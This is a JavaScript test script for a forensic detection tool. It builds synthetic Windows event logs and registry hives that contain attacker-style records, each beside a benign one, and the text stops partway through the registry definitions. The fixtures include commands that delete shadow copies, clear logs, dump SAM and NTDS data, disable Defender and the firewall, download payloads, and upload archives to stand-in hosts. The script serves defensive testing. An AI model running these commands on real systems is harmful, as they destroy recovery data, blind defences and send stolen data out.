// The signs taken from the JWDFIR field notes, tried on made-up event logs and registry hives written in the real
// formats: usage is node worker_signs.js <repo>. Prints what the readers say about each record, and the findings
// the worker makes of all of them together. Each record that tells something has an ordinary one beside it.
const path = require("path"), root = process.argv[2];
global.window = {}; global.self = global;
for (const n of ["patterns.js", "worker.js"]) require(path.join(root, "docs", n));
for (const kind of ["evtx", "registry", "text"]) for (const n of [kind + ".js", kind + ".make.js"]) require(path.join(root, "docs", "evidence", n));
global.TRAWL_READ = {};
for (const [k, r] of Object.entries(window.TRAWL_READERS)) global.TRAWL_READ[k] = new Function("return (" + r.toString() + ")()")();
const make = (kind) => new Function("return (" + window.TRAWL_MAKERS[kind].toString() + ")()")(), evtx = make("evtx"), reg = make("registry");
const T = 1773445260, sid = (value) => ({ type: "sid", value }), ME = "S-1-5-21-1111111111-2222222222-3333333333-1001";
const by = { SubjectUserSid: sid(ME), SubjectUserName: "j.example", SubjectDomainName: "EXAMPLE" }, machine = { SubjectUserSid: sid("S-1-5-18"), SubjectUserName: "DC02$", SubjectDomainName: "EXAMPLE" };
const FIREWALL = "Microsoft-Windows-Windows Firewall With Advanced Security", SYSMON = "Microsoft-Windows-Sysmon", GATE = "Microsoft-Windows-TerminalServices-Gateway", WINRM = "Microsoft-Windows-WinRM";
const COPY = "{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}", SPARE = "C:\\Windows\\Temp\\copy\\ntds.dit";
const ticket = { TargetUserName: "j.example@EXAMPLE.TEST", TargetDomainName: "EXAMPLE.TEST", Status: "0x0", IpAddress: "::ffff:10.0.0.31" };
const rule = { RuleName: "Web Management", Direction: 1, Action: 3, LocalPorts: "8443", ApplicationPath: "", ModifyingUser: sid(ME), ModifyingApplication: "C:\\Windows\\System32\\netsh.exe" };
const ran = (NewProcessName, CommandLine) => ({ ...by, TargetUserName: "-", TargetDomainName: "-", TargetUserSid: sid("S-1-0-0"), NewProcessName, CommandLine, ParentProcessName: "C:\\Windows\\System32\\cmd.exe" });
const SYS = "C:\\Windows\\System32\\", INTEGRITY = "Microsoft-Windows-CodeIntegrity/Operational", DEFENDER = "Microsoft-Windows-Windows Defender/Operational";
// [name, channel, number, provider, values, sid]. A name that starts with "no " is an ordinary record.
const CASES = [
  ["dcsync", "Security", 4662, "", { ...by, Properties: "%%7688 " + COPY }], ["no dcsync", "Security", 4662, "", { ...machine, Properties: "%%7688 " + COPY }],
  ["clock", "Security", 4616, "", { ...by, PreviousTime: "2026-03-13T23:41:00Z", NewTime: "2024-01-01T10:00:00Z", ProcessName: SYS + "cmd.exe" }], ["no clock", "Security", 4616, "", { ...by, PreviousTime: "2026-03-13T23:41:00Z", NewTime: "2026-03-13T23:41:04Z" }],
  ["task deleted", "Security", 4699, "", { ...by, TaskName: "\\Updater" }], ["no task deleted", "Security", 4699, "", { ...by, TaskName: "\\Microsoft\\Windows\\Defrag\\ScheduledDefrag" }],
  ["audit off", "Security", 4719, "", { ...by, SubcategoryGuid: "{0CCE9215-69AE-11D9-BED3-505054503030}", AuditPolicyChanges: "%%8448" }], ["no audit off", "Security", 4719, "", { ...by, SubcategoryGuid: "{0CCE9215-69AE-11D9-BED3-505054503030}", AuditPolicyChanges: "%%8449" }],
  ["locked out", "Security", 4740, "", { ...machine, TargetUserName: "j.example", TargetDomainName: "WKS-7" }],
  ["computer account", "Security", 4741, "", { ...by, TargetUserName: "WKS-99$", TargetDomainName: "EXAMPLE" }],
  ["no password asked", "Security", 4768, "", { ...ticket, TargetUserName: "svc_old", PreAuthType: "0", TicketEncryptionType: "0x17" }], ["no no password asked", "Security", 4768, "", { ...ticket, TargetUserName: "j.example", PreAuthType: "2", TicketEncryptionType: "0x12" }],
  ["ticket for a certificate", "Security", 4768, "", { ...ticket, TargetUserName: "administrator", PreAuthType: "16", CertIssuerName: "EXAMPLE-CA", CertSerialNumber: "6100", CertThumbprint: "AB" }],
  ...["svc_sql", "svc_web", "svc_backup", "svc_print", "svc_mail", "svc_scan"].map((ServiceName) => ["roast " + ServiceName, "Security", 4769, "", { ...ticket, ServiceName, TicketEncryptionType: "0x17" }]),
  ["no roast", "Security", 4769, "", { ...ticket, ServiceName: "svc_sql", TicketEncryptionType: "0x12" }], ["no roast of a computer", "Security", 4769, "", { ...ticket, ServiceName: "FS01$", TicketEncryptionType: "0x17" }],
  ["kerberos refused", "Security", 4771, "", { TargetUserName: "administrator", Status: "0x18", IpAddress: "::ffff:10.0.0.31" }], ["no kerberos refused", "Security", 4771, "", { TargetUserName: "FS01$", Status: "0x18", IpAddress: "::1" }],
  ["ntlm refused", "Security", 4776, "", { TargetUserName: "administrator", Workstation: "KALI", Status: "0xc000006a" }], ["no ntlm refused", "Security", 4776, "", { TargetUserName: "administrator", Workstation: "WKS-7", Status: "0x0" }],
  ["renamed", "Security", 4781, "", { ...by, OldTargetUserName: "WKS-99$", NewTargetUserName: "DC01" }], ["no renamed", "Security", 4781, "", { ...by, OldTargetUserName: "Administrators", NewTargetUserName: "Administrators" }],
  ["certificate for another", "Security", 4887, "", { Requester: "EXAMPLE\\j.example", RequestId: "41", Attributes: "CertificateTemplate:WebServer\r\nSAN:upn=administrator@example.test", Subject: "CN=j.example" }],
  ["policy changed", "Security", 5136, "", { ...by, ObjectDN: "CN={A0000001},CN=Policies,CN=System,DC=example,DC=test", ObjectClass: "groupPolicyContainer", AttributeLDAPDisplayName: "gPCMachineExtensionNames", OperationType: "%%14674", AttributeValue: "[{00}]" }],
  ["act as anyone", "Security", 5136, "", { ...by, ObjectDN: "CN=FS01,OU=Servers,DC=example,DC=test", ObjectClass: "computer", AttributeLDAPDisplayName: "msDS-AllowedToActOnBehalfOfOtherIdentity", OperationType: "%%14674", AttributeValue: "x" }],
  ["no directory change", "Security", 5136, "", { ...by, ObjectDN: "CN=J Example,DC=example,DC=test", ObjectClass: "user", AttributeLDAPDisplayName: "telephoneNumber", OperationType: "%%14674", AttributeValue: "x" }],
  ["admin share", "Security", 5145, "", { ...by, ShareName: "\\\\*\\ADMIN$", ShareLocalPath: "\\??\\C:\\Windows", RelativeTargetName: "abcd.exe", AccessMask: "0x2", IpAddress: "10.0.0.31" }], ["no admin share", "Security", 5145, "", { ...by, ShareName: "\\\\*\\HR", ShareLocalPath: "\\??\\C:\\HR", RelativeTargetName: "a.docx", AccessMask: "0x2", IpAddress: "10.0.0.31" }],
  ["control pipe", "Security", 5145, "", { ...by, ShareName: "\\\\*\\IPC$", RelativeTargetName: "svcctl", AccessMask: "0x3", IpAddress: "10.0.0.31" }], ["no control pipe", "Security", 5145, "", { ...by, ShareName: "\\\\*\\IPC$", RelativeTargetName: "srvsvc", AccessMask: "0x3", IpAddress: "10.0.0.31" }],
  ["hives saved", "Security", 4688, "", ran(SYS + "reg.exe", "reg save hklm\\sam C:\\Windows\\Temp\\s.hiv")], ["ordinary reg", "Security", 4688, "", ran(SYS + "reg.exe", "reg query hklm\\software\\Example")],
  ["shadows deleted", "Security", 4688, "", ran(SYS + "vssadmin.exe", "vssadmin delete shadows /all /quiet")], ["ordinary vssadmin", "Security", 4688, "", ran(SYS + "vssadmin.exe", "vssadmin list shadows")],
  ["logs cleared", "Security", 4688, "", ran(SYS + "wevtutil.exe", "wevtutil cl Security")], ["ordinary wevtutil", "Security", 4688, "", ran(SYS + "wevtutil.exe", "wevtutil qe System /c:5")],
  ["service off", "System", 7040, "Service Control Manager", { param1: "Volume Shadow Copy", param2: "demand start", param3: "disabled", param4: "VSS" }], ["no service off", "System", 7040, "Service Control Manager", { param1: "Background Intelligent Transfer Service", param2: "auto start", param3: "demand start", param4: "BITS" }],
  ["ntds copy", "Application", 326, "ESENT", { a: "ntdsutil", b: "1", c: "", d: "1", e: SPARE }], ["no ntds copy", "Application", 326, "ESENT", { a: "lsass", b: "1", c: "", d: "1", e: "C:\\Windows\\NTDS\\ntds.dit" }],
  ["sql shell", "Application", 15457, "MSSQLSERVER", { 0: "xp_cmdshell", 1: "0", 2: "1" }], ["no sql shell", "Application", 15457, "MSSQLSERVER", { 0: "max degree of parallelism", 1: "0", 2: "4" }],
  ["sql refused", "Application", 18456, "MSSQLSERVER", { 0: "sa", 1: "Reason: Password did not match that for the login provided.", 2: "[CLIENT: 203.0.113.7]" }],
  ["screenconnect command", "Application", 200, "ScreenConnect Client (a1b2c3d4e5f6a7b8)", { 0: "Executed command of length: 21" }], ["no screenconnect", "Application", 200, "Example Program", { 0: "Started" }],
  ["wmi", "Microsoft-Windows-WMI-Activity/Operational", 5861, "", { Namespace: "//./root/subscription", ESS: "Updater", CONSUMER: "CommandLineEventConsumer=\"Updater\"", PossibleCause: "CommandLineTemplate = \"powershell.exe -File C:\\\\ProgramData\\\\a.ps1\"" }],
  ["no wmi", "Microsoft-Windows-WMI-Activity/Operational", 5861, "", { Namespace: "//./root/subscription", ESS: "SCM Event Log Filter", CONSUMER: "NTEventLogEventConsumer=\"SCM Event Log Consumer\"", PossibleCause: "" }],
  ["winrm out", WINRM + "/Operational", 6, "", { connection: "ws01.example.test/wsman?PSVersion=5.1" }, ME], ["no winrm out", WINRM + "/Operational", 6, "", { connection: "localhost/wsman" }, ME],
  ["winrm in", WINRM + "/Operational", 91, "", { resourceUri: "http://schemas.microsoft.com/powershell/Microsoft.PowerShell" }, ME],
  ["gateway", GATE + "/Operational", 302, "", { Username: "EXAMPLE\\j.example", IpAddress: "203.0.113.7:51234", Resource: "fs01.example.test" }], ["gateway inside", GATE + "/Operational", 302, "", { Username: "EXAMPLE\\a.example", IpAddress: "10.0.0.15:51234", Resource: "fs01.example.test" }],
  ["firewall", FIREWALL + "/Firewall", 2004, "", rule], ["no firewall", FIREWALL + "/Firewall", 2004, "", { ...rule, RuleName: "Example App", ApplicationPath: "C:\\Program Files\\Example\\a.exe", ModifyingApplication: "C:\\Windows\\System32\\svchost.exe" }], ["no firewall block", FIREWALL + "/Firewall", 2004, "", { ...rule, Action: 2 }],
  ["backup catalogue", "Microsoft-Windows-Backup", 524, "", {}],
  ["dns plug-in", "Microsoft-Windows-DNSServer/Audit", 541, "", { Setting: "ServerLevelPluginDll", Scope: ".", NewValue: "\\\\10.0.0.31\\s\\a.dll" }, ME], ["no dns plug-in", "Microsoft-Windows-DNSServer/Audit", 541, "", { Setting: "Forwarders", NewValue: "10.0.0.1" }, ME],
  ["mailbox out", "MSExchange Management", 1, "", { 0: "New-MailboxExportRequest", 1: "-Mailbox \"j.example\" -FilePath \"\\\\127.0.0.1\\c$\\inetpub\\wwwroot\\a.aspx\"", 2: "EXAMPLE\\j.example" }], ["no mailbox out", "MSExchange Management", 1, "", { 0: "Get-Mailbox", 1: "", 2: "EXAMPLE\\a.example" }],
  ["lsass read", SYSMON + "/Operational", 10, "", { SourceImage: "C:\\ProgramData\\a.exe", TargetImage: SYS + "lsass.exe", GrantedAccess: "0x1410", SourceUser: "EXAMPLE\\j.example" }], ["no lsass read", SYSMON + "/Operational", 10, "", { SourceImage: "C:\\Program Files\\Example Antivirus\\scan.exe", TargetImage: SYS + "lsass.exe", GrantedAccess: "0x1410" }], ["no lsass peek", SYSMON + "/Operational", 10, "", { SourceImage: "C:\\ProgramData\\a.exe", TargetImage: SYS + "lsass.exe", GrantedAccess: "0x1000" }],
  ["older time", SYSMON + "/Operational", 2, "", { Image: "C:\\ProgramData\\a.exe", TargetFilename: "C:\\Windows\\b.exe", CreationUtcTime: "2019-01-01 10:00:00.000", PreviousCreationUtcTime: "2026-03-13 23:00:00.000" }], ["no older time", SYSMON + "/Operational", 2, "", { Image: "C:\\ProgramData\\a.exe", TargetFilename: "C:\\Windows\\b.exe", CreationUtcTime: "2026-03-13 22:59:00.000", PreviousCreationUtcTime: "2026-03-13 23:00:00.000" }],
  // from MITRE ATT&CK, Sigma and the LOLBAS project: see THREAT-DATA.md
  ["tool service", "System", 7045, "Service Control Manager", { ServiceName: "BTOBTO", ImagePath: "%COMSPEC% /Q /c echo dir ^> \\\\127.0.0.1\\C$\\__output 2^>^&1 > %TEMP%\\execute.bat & %COMSPEC% /Q /c %TEMP%\\execute.bat", ServiceType: "user mode service", StartType: "demand start", AccountName: "LocalSystem" }],
  ["tool service, renamed", "System", 7045, "Service Control Manager", { ServiceName: "abcdef", ImagePath: "cmd.exe /c echo abcdef > \\\\.\\pipe\\abcdef", ServiceType: "user mode service", StartType: "demand start", AccountName: "LocalSystem" }],
  ["ordinary service", "System", 7045, "Service Control Manager", { ServiceName: "Example Updater", ImagePath: "\"C:\\Program Files\\Example\\updater.exe\" /svc", ServiceType: "user mode service", StartType: "auto start", AccountName: "LocalSystem" }],
  ["tool pipe", SYSMON + "/Operational", 17, "", { PipeName: "\\postex_ab12", Image: "C:\\ProgramData\\a.exe", User: "EXAMPLE\\j.example" }], ["no tool pipe", SYSMON + "/Operational", 17, "", { PipeName: "\\mojo.1234.5678.90", Image: "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" }], ["no tool pipe opened", SYSMON + "/Operational", 18, "", { PipeName: "\\lsass", Image: SYS + "svchost.exe" }],
  ["driver stopped", INTEGRITY, 3077, "", { "File Name": "\\Device\\HarddiskVolume3\\ProgramData\\weak.sys", "Process Name": "System", PolicyName: "Microsoft Windows Driver Policy" }], ["driver loaded", INTEGRITY, 3021, "", { FileNameLength: "40", FileNameBuffer: "\\Device\\HarddiskVolume3\\Windows\\Temp\\old.sys" }],
  ["no driver stopped", INTEGRITY, 3077, "", { "File Name": "\\Device\\HarddiskVolume3\\Program Files\\Example\\helper.dll", "Process Name": "a.exe", PolicyName: "VerifiedAndReputableDesktop" }], ["no driver", INTEGRITY, 3085, "", { FileNameBuffer: "a.sys" }],
  ["behaviour stopped", DEFENDER, 1121, "", { ID: "D4F940AB-401B-4EFC-AADC-AD5F3C50688A", Path: SYS + "cmd.exe", "Process Name": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", User: "EXAMPLE\\j.example" }],
  ["behaviour noted", DEFENDER, 1122, "", { ID: "A8F5898E-1DC8-49A9-9878-85004B8A61E6", Path: "C:\\inetpub\\wwwroot\\a.aspx", "Process Name": SYS + "inetsrv\\w3wp.exe", User: "NT AUTHORITY\\SYSTEM" }],
  ["no behaviour stopped", DEFENDER, 1121, "", { ID: "9E6C4E1F-7D60-472F-BA1A-A39EF669E4B2", Path: SYS + "lsass.exe", "Process Name": "C:\\Program Files\\Example\\updater.exe", User: "NT AUTHORITY\\SYSTEM" }],
  ["injected", SYSMON + "/Operational", 8, "", { SourceImage: "C:\\ProgramData\\a.exe", TargetImage: SYS + "notepad.exe" }], ["no injected", SYSMON + "/Operational", 8, "", { SourceImage: SYS + "csrss.exe", TargetImage: SYS + "cmd.exe" }],
];

// Commands, each tried alone against the rules that read commands: [the rule it has to give, or "", the program, the command].
const COMMANDS = [
  ["ev-cred-command", "rdrleakdiag.exe", "rdrleakdiag.exe /p 640 /o C:\\Windows\\Temp /fullmemdmp /wait 1"], ["", "rdrleakdiag.exe", "rdrleakdiag.exe /p 4120 /o C:\\Logs"],
  ["ev-cred-command", "wbadmin.exe", "wbadmin start recovery -version:03/14/2026-01:00 -itemtype:file -items:c:\\windows\\ntds\\ntds.dit -recoverytarget:C:\\Temp"], ["", "wbadmin.exe", "wbadmin start backup -backupTarget:E: -include:C: -quiet"],
  ["ev-cred-command", "findstr.exe", "findstr /S /I cpassword \\\\example.test\\sysvol\\example.test\\policies\\*.xml"], ["", "findstr.exe", "findstr /S /I error C:\\Logs\\*.log"],
  ["ev-cred-command", "a.exe", "a.exe privilege::debug token::elevate exit"],
  ["ev-recovery", "powershell.exe", "powershell Disable-ComputerRestore -Drive C:\\"],
  ["ev-cover-command", "fltmc.exe", "fltmc unload SysmonDrv"], ["", "fltmc.exe", "fltmc instances"], ["ev-cover-command", "reg.exe", "reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\MiniNt"], ["ev-cover-command", "logman.exe", "logman stop EventLog-Security -ets"],
  ["ev-blind-command", "bcdedit.exe", "bcdedit /set {default} safeboot network"], ["", "bcdedit.exe", "bcdedit /enum"], ["ev-blind-command", "netsh.exe", "netsh advfirewall set allprofiles state off"], ["", "netsh.exe", "netsh advfirewall show allprofiles"],
  ["ev-blind-command", "sc.exe", "sc stop WinDefend"], ["", "sc.exe", "sc query WinDefend"], ["ev-blind-command", "taskkill.exe", "taskkill /f /im SentinelAgent.exe"], ["", "taskkill.exe", "taskkill /im notepad.exe"],
  ["ev-proxy", "certutil.exe", "certutil -urlcache -split -f https://203.0.113.9/a.txt C:\\ProgramData\\a.exe"], ["", "certutil.exe", "certutil -hashfile C:\\Tools\\a.exe SHA256"], ["ev-proxy", "mshta.exe", "mshta https://files.example/a.hta"], ["", "mshta.exe", "mshta C:\\Program Files\\Example\\welcome.hta"],
  ["ev-proxy", "regsvr32.exe", "regsvr32 /s /n /u /i:https://files.example/a.sct scrobj.dll"], ["", "regsvr32.exe", "regsvr32 /s C:\\Program Files\\Example\\a.dll"], ["ev-proxy", "rundll32.exe", "rundll32.exe dfshim.dll,ShOpenVerbApplication https://files.example/a.application"], ["", "rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"],
  ["ev-process", "MpCmdRun.exe", "MpCmdRun.exe -DownloadFile -url https://files.example/a.exe -path C:\\ProgramData\\a.exe"], ["", "MpCmdRun.exe", "MpCmdRun.exe -Scan -ScanType 1"], ["ev-proxy", "msiexec.exe", "msiexec /q /i https://files.example/a.msi"], ["", "msiexec.exe", "msiexec /i C:\\Install\\a.msi /qn"],
  ["ev-proxy", "wmic.exe", "wmic /node:10.0.0.5 process call create \"cmd /c whoami\""], ["", "wmic.exe", "wmic os get caption"], ["ev-proxy", "ssh.exe", "ssh -o ProxyCommand=\"mshta.exe a\" a"], ["", "ssh.exe", "ssh j.example@fs01.example.test"], ["ev-proxy", "conhost.exe", "conhost.exe --headless cmd /c a.bat"], ["", "conhost.exe", "conhost.exe 0xffffffff -ForceV1"],
  ["ev-proxy", "MSBuild.exe", "MSBuild.exe C:\\ProgramData\\DeviceHealth\\project.xml"], ["", "MSBuild.exe", "MSBuild.exe C:\\Users\\j.example\\source\\shop\\shop.csproj /p:Configuration=Release"], ["", "MSBuild.exe", "MSBuild.exe C:\\ProgramData\\Jenkins\\.jenkins\\workspace\\shop\\build.xml"],
  ["ev-machine-key", "findstr.exe", "findstr /S machineKey C:\\inetpub\\wwwroot\\web.config"], ["", "powershell.exe", "powershell Update-SPMachineKey -WebApplication https://intranet.example.test"], ["", "icacls.exe", "icacls C:\\ProgramData\\Microsoft\\Crypto\\RSA\\MachineKeys"],
  ["", "powershell.exe", "powershell Import-PfxCertificate -Flags MachineKeySet"],
  ["ev-sent-command", "curl.exe", "curl.exe -T C:\\ProgramData\\a.7z https://files.example/in/"], ["ev-sent-command", "curl.exe", "curl -s -F \"file=@C:\\ProgramData\\b.zip\" https://files.example/up"], ["", "curl.exe", "curl -T build.zip https://10.0.0.8/builds/"], ["", "curl.exe", "curl -fsS https://files.example/status"],
  ["ev-sent-command", "powershell.exe", "powershell Invoke-RestMethod -Uri https://files.example/up -Method Put -InFile C:\\ProgramData\\c.zip"], ["", "powershell.exe", "powershell Invoke-RestMethod https://files.example/api -Method Post -Body $body"],
  ["ev-sent-command", "pscp.exe", "pscp.exe -batch C:\\ProgramData\\d.7z drop@203.0.113.60:in/"], ["", "scp.exe", "scp C:\\Tools\\a.zip j.example@10.0.0.31:/srv/"], ["ev-sent-command", "ftp.exe", "ftp -n -s:C:\\ProgramData\\f.txt"], ["", "ftp.exe", "ftp files.example"],
];

// What a server program started: [is it told, what started it, the program, the command, the account]. The rule makes one finding for each server.
const POOL = { SubjectUserSid: sid("S-1-5-82-1111111111-2222222222"), SubjectUserName: "portal", SubjectDomainName: "IIS APPPOOL" }, SQL = { SubjectUserSid: sid("S-1-5-80-1111111111"), SubjectUserName: "MSSQLSERVER", SubjectDomainName: "NT SERVICE" };
const IIS = SYS + "inetsrv\\w3wp.exe", BASE = "C:\\Program Files\\Microsoft SQL Server\\MSSQL16.MSSQLSERVER\\MSSQL\\Binn\\sqlservr.exe", NET = "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\", TOMCAT = "C:\\Tomcat 9.0\\bin\\tomcat9.exe", PG = "C:\\Program Files\\PostgreSQL\\16\\bin\\postgres.exe";
const SERVED = [
  [true, IIS, SYS + "cmd.exe", "cmd.exe /c whoami", POOL], [false, IIS, NET + "csc.exe", "csc.exe /noconfig /fullpaths @\"C:\\Windows\\Temp\\a.cmdline\"", POOL], [false, IIS, NET + "vbc.exe", "vbc.exe /noconfig @\"C:\\Windows\\Temp\\b.cmdline\"", POOL],
  [true, SYS + "cmd.exe", SYS + "nltest.exe", "nltest /dclist:example", POOL], [false, SYS + "cmd.exe", SYS + "nltest.exe", "nltest /sc_query:example", by], [true, IIS, "C:\\ProgramData\\a.exe", "a.exe -started-by-the-site", POOL], [false, SYS + "svchost.exe", IIS, "w3wp.exe -ap portal", POOL],
  [true, BASE, SYS + "cmd.exe", "\"cmd.exe\" /c dir c:\\inetpub", SQL], [true, BASE, SYS + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell -c get-process", by], [false, BASE, "C:\\Program Files\\Microsoft SQL Server\\fdlauncher.exe", "fdlauncher.exe -s MSSQL16", SQL],
  [true, TOMCAT, SYS + "cmd.exe", "cmd /c net user support /add", machine], [true, TOMCAT, SYS + "cmd.exe", "cmd /c curl -o a.txt https://files.example/a", machine], [false, TOMCAT, SYS + "cmd.exe", "cmd /c wkhtmltopdf report.html report.pdf", machine],
  [false, PG, SYS + "cmd.exe", "cmd.exe /c copy \"pg_wal\\0001\" \"E:\\archive\\0001\"", machine], [false, "C:\\Tools\\not-w3wp.exe", SYS + "cmd.exe", "cmd /c echo not the server", by],
  // File transfer and sharing servers.
  [true, "C:\\CrushFTP\\crushftpservice.exe", SYS + "cmd.exe", "cmd /c dir c:\\crushftp", machine], [true, "C:\\Program Files (x86)\\Gladinet Cloud Enterprise\\GladinetCloudMonitor.exe", SYS + "cmd.exe", "cmd /c ver > c:\\a.txt", machine],
  [true, "C:\\Harmony\\jre\\bin\\javaw.exe", SYS + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell -NonInteractive -c get-date", machine], [false, "C:\\Program Files\\Reports\\jre\\bin\\javaw.exe", SYS + "cmd.exe", "cmd /c nightly-report.bat", machine],
];
const says = {}, bytesOf = (cases, commands = []) => evtx.log({ channel: cases[0][1], computer: "DC01.example.test", events: cases.map(([, , id, provider, data, who], i) => ({ id, t: T + CASES.indexOf(cases[i]) * 60, provider: provider || cases[0][1].split("/")[0], sid: who || "S-1-5-18", data }))
  .concat(commands.map(([, name, line], i) => ({ id: 4688, t: T + (i + 10) * 86400, provider: "Security", sid: "S-1-5-18", data: ran(SYS + name, line) }))) }); // a day apart, so that nothing else is near
for (const one of CASES) {
  const got = TRAWL_READ.evtx.read(bytesOf([one]), { name: one[1].replace("/", "%4") + ".evtx" });
  says[one[0]] = got.events.map((e) => [e.kind, e.what, e.who, e.path, e.command || "", e.detail]);
}
const files = [], LOGS = "C/Windows/System32/winevt/Logs/";
for (const channel of new Set(CASES.map((c) => c[1]))) files.push([LOGS + channel.replace("/", "%4") + ".evtx", bytesOf(CASES.filter((c) => c[1] === channel), channel === "Security" ? COMMANDS : [])]);
// In a log Windows put aside when it was full, which has a name of its own.
files.push([LOGS + "Archive-Security-2026-08-01-02-10-33-512.evtx", evtx.log({ channel: "Security", computer: "DC01.example.test", events: SERVED.map(([, ParentProcessName, name, line, who], i) =>
  ({ id: 4688, t: T + (i + 100) * 86400, provider: "Security", sid: "S-1-5-18", data: { ...ran(name, line), ...who, ParentProcessName } })) })]);

// SQL Server's own log has two lines the Application log has too, and 25 tries from one address that only it has.
const when = (name) => T + CASES.findIndex(([n]) => n === name) * 60;
files.push(["C/Program Files/Microsoft SQL Server/MSSQL16.MSSQLSERVER/MSSQL/Log/ERRORLOG", make("text").sqlServer([{ t: when("sql shell"), option: "xp_cmdshell", from: 0, to: 1 }, { t: when("sql refused"), failed: "sa", ip: "203.0.113.7" },
  ...Array.from({ length: 25 }, (_, i) => ({ t: T + 40000 + i * 3, failed: "sa", ip: "203.0.113.99" }))], 0)]);

// ---- the registry's part
const S = "ControlSet001\\", U = "Software\\", at = (n) => T + 86400 + n * 60;
const trust = (last) => { const d = new Uint8Array(24), v = new DataView(d.buffer); v.setBigUint64(0, (BigInt(at(0)) + 11644473600n) * 10000000n, true); d.set(last, 20); return d; };
const hives = {
  "C/Windows/System32/config/SYSTEM": ["SYSTEM", { Select: { values: { Current: 1 } }, [S + "Control\\ComputerName\\ComputerName"]: { values: { ComputerName: "DC01" } }, [S + "Services\\Tcpip"]: { values: {} },
    [S + "Services\\PortProxy\\v4tov4\\tcp"]: { t: at(1), values: { "0.0.0.0/8443": "10.0.0.31/3389" } }, [S + "Services\\CertSvc\\Configuration\\EXAMPLE-CA\\PolicyModules\\CertificateAuthority_MicrosoftDefault.Policy"]: { t: at(2), values: { EditFlags: 0x15014e | 0x40000 } },
    // Each list has Windows' own entries, and one that is not.
    [S + "Control\\Lsa"]: { t: at(8), values: { "Security Packages": ['""', "kerberos", "msv1_0", "mimilib"], "Notification Packages": ["scecli", "C:\\ProgramData\\filter"], "Authentication Packages": ["msv1_0"], DisableRestrictedAdmin: 0, EveryoneIncludesAnonymous: 1, LimitBlankPasswordUse: 1 } },
    [S + "Control\\SafeBoot\\Network\\AnyDesk"]: { t: at(8), values: { "": "Service" } }, [S + "Services\\LanmanServer\\Parameters"]: { t: at(8), values: { NullSessionShares: ["COMCFG", "Everything"] } }, [S + "Control\\SecurityProviders\\WDigest"]: { t: at(9), values: { UseLogonCredential: 1 } }, [S + "Control\\MiniNt"]: { t: at(10), values: {} },
    [S + "Control\\Session Manager"]: { t: at(8), values: { BootExecute: ["autocheck autochk *"] } }, [S + "Control\\Session Manager\\AppCertDlls"]: { t: at(8), values: { a: "C:\\ProgramData\\cert.dll" } },
    [S + "Control\\Print\\Monitors\\Local Port"]: { values: { Driver: "localspl.dll" } }, [S + "Control\\Print\\Monitors\\Example Printer"]: { t: at(8), values: { Driver: "exmon.dll" } }, [S + "Control\\Print\\Monitors\\Other"]: { t: at(8), values: { Driver: "C:\\ProgramData\\mon.dll" } },
    [S + "Services\\W32Time\\TimeProviders\\NtpClient"]: { values: { DllName: "%systemroot%\\system32\\w32time.dll", Enabled: 1 } }, [S + "Services\\W32Time\\TimeProviders\\Clock"]: { t: at(8), values: { DllName: "C:\\Windows\\System32\\clock.dll", Enabled: 1 } },
    [S + "Control\\NetworkProvider\\Order"]: { values: { ProviderOrder: "RDPNP,LanmanWorkstation,Spy" } }, [S + "Services\\LanmanWorkstation\\NetworkProvider"]: { values: { ProviderPath: "%SystemRoot%\\System32\\ntlanman.dll" } }, [S + "Services\\Spy\\NetworkProvider"]: { t: at(8), values: { ProviderPath: "%SystemRoot%\\System32\\spy.dll" } },
    [S + "Services\\WinSock2\\Parameters"]: { values: { AutodialDLL: "C:\\Windows\\System32\\rasadhlp.dll" } }, [S + "Control\\Terminal Server"]: { values: { fDenyTSConnections: 0 } }, [S + "Control\\Terminal Server\\WinStations\\RDP-Tcp"]: { t: at(8), values: { UserAuthentication: 0 } } }],
  "C/Windows/System32/config/SOFTWARE": ["SOFTWARE", { "Microsoft\\Windows NT\\CurrentVersion": { values: { ProductName: "Windows Server 2022" } }, "Microsoft\\Windows\\CurrentVersion\\Run": { values: {} },
    "Microsoft\\Windows NT\\CurrentVersion\\SilentProcessExit\\notepad.exe": { t: at(3), values: { MonitorProcess: "C:\\ProgramData\\a.exe", ReportingMode: 1 } },
    "Microsoft\\Windows NT\\CurrentVersion\\Windows": { t: at(8), values: { AppInit_DLLs: "C:\\ProgramData\\init.dll", LoadAppInit_DLLs: 1 } }, "Wow6432Node\\Microsoft\\Windows NT\\CurrentVersion\\Windows": { values: { AppInit_DLLs: "", LoadAppInit_DLLs: 0 } },
    "Microsoft\\Active Setup\\Installed Components\\{a0000001}": { t: at(8), values: { StubPath: "C:\\Users\\Public\\setup.exe" } }, "Microsoft\\Active Setup\\Installed Components\\{a0000002}": { values: { StubPath: "C:\\Windows\\System32\\Rundll32.exe C:\\Windows\\System32\\mscories.dll,Install" } }, "Microsoft\\Active Setup\\Installed Components\\{a0000003}": { values: { StubPath: "\"C:\\Program Files\\Google\\Chrome\\Application\\1.2.3\\Installer\\chrmstp.exe\" --configure-user-settings" } },
    "Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\guard.exe": { t: at(3), values: { MinimumStackCommitInBytes: 0x88888888 } }, "Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\svchost.exe": { t: at(3), values: { MinimumStackCommitInBytes: 0x8000 } },
    "Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\backup.exe": { t: at(3), values: { Debugger: "systray.exe" } },
    "Microsoft\\Windows\\CurrentVersion\\Uninstall\\One": { t: at(3), values: { DisplayName: "AnyDesk", SystemComponent: 1 } }, "Microsoft\\Windows\\CurrentVersion\\Uninstall\\Two": { t: at(3), values: { DisplayName: "TeamViewer Host" } }, "Microsoft\\Windows\\CurrentVersion\\Uninstall\\Three": { t: at(3), values: { DisplayName: "Example Runtime", SystemComponent: 1 } },
    "Microsoft\\Windows\\CurrentVersion\\Uninstall\\Four": { t: at(3), values: { DisplayName: "ZeroTier One", SystemComponent: 1 } },
